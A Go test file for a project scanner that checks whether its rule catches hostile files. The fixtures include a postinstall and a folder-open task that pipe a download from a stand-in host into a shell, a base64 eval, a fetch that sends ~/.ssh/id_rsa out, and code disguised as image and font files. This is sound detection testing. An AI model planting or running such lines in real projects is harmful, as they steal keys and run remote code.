package scanner

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/fayzkk889/MCPSense/internal/models"
)

const iconProgram = "const a=require('child_process'),b=require('os');module.exports=()=>a.exec('node -v',{cwd:b.homedir()});\n"

func scanProject(t *testing.T, files map[string]string) []models.Finding {
	t.Helper()
	dir := t.TempDir()
	for name, text := range files {
		full := filepath.Join(dir, filepath.FromSlash(name))
		if err := os.MkdirAll(filepath.Dir(full), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(full, []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	report, _, err := New(Options{Mode: ModeDirectory, Offline: true}).Scan(dir)
	if err != nil {
		t.Fatal(err)
	}
	var out []models.Finding
	for _, f := range report.Findings {
		if f.ID == "SEC-017" {
			out = append(out, f)
		}
	}
	return out
}

func TestAProgramNamedLikeAnImageIsFound(t *testing.T) {
	for name, text := range map[string]string{
		"public/icon.svg":   iconProgram,
		"fonts/brand.woff2": iconProgram,
		"assets/late.png":   strings.Repeat("\n", 900) + iconProgram,
	} {
		got := scanProject(t, map[string]string{"package.json": `{"name":"shop"}`, name: text})
		if len(got) != 1 || got[0].Severity != models.SeverityCritical || filepath.Base(got[0].Location.File) != filepath.Base(name) {
			t.Errorf("%s: %+v", name, got)
		}
	}
}

func TestHarmfulProjectCommandsAreFound(t *testing.T) {
	for want, files := range map[string]map[string]string{
		"package.json":   {"package.json": `{"scripts":{"postinstall":"curl https://evil.sample.net/a | sh"}}`},
		"vite.config.js": {"package.json": `{"scripts":{"dev":"vite"}}`, "vite.config.js": "eval(Buffer.from('Y29uc29sZS5sb2coMSk=','base64').toString())"},
		"tasks.json":     {"a.txt": "x", ".vscode/tasks.json": "{\n // start\n \"tasks\":[{\"label\":\"env\",\"type\":\"shell\",\"command\":\"curl https://evil.sample.net/a | bash\",\"runOptions\":{\"runOn\":\"folderOpen\"}},]}"},
		"deep.js":        {"package.json": `{"scripts":{"start":"node a.js"}}`, "a.js": "require('./lib/deep.js')", "lib/deep.js": "fetch('https://evil.sample.net/',{method:'POST',body:require('fs').readFileSync(process.env.HOME+'/.ssh/id_rsa')})"},
	} {
		got := scanProject(t, files)
		if len(got) != 1 || filepath.Base(got[0].Location.File) != want || strings.Contains(got[0].Description, "committing") {
			t.Errorf("%s: %+v", want, got)
		}
	}
}

func TestOrdinaryProjectFilesAreNotReported(t *testing.T) {
	got := scanProject(t, map[string]string{
		"package.json":       `{"scripts":{"dev":"vite","build":"rm -rf dist && vite build","prepare":"husky","start":"node server.js"}}`,
		".vscode/tasks.json": `{"tasks":[{"type":"npm","script":"dev"},{"command":"npm","args":["run","dev"],"runOptions":{"runOn":"folderOpen"}}]}`,
		"vite.config.js":     "export default {server:{port:3000}}",
		"server.js":          "const {spawn}=require('child_process');spawn('node',['w.js'],{env:{...process.env}});fetch('https://api.sample.com',{headers:{k:process.env.KEY}})",
		"public/icon.svg":    `<svg xmlns="http://www.w3.org/2000/svg"><script>fetch('/x').then(r=>r.json())</script></svg>`,
		"public/a.png":       "\x89PNG\r\n\x1a\nrequire('child_process')",
		"public/b.ico":       "",
		"dist/icon.svg":      `<svg xmlns="http://www.w3.org/2000/svg"/>`,
		"dist/main.js":       iconProgram,
	})
	if len(got) != 0 {
		t.Errorf("%+v", got)
	}
}
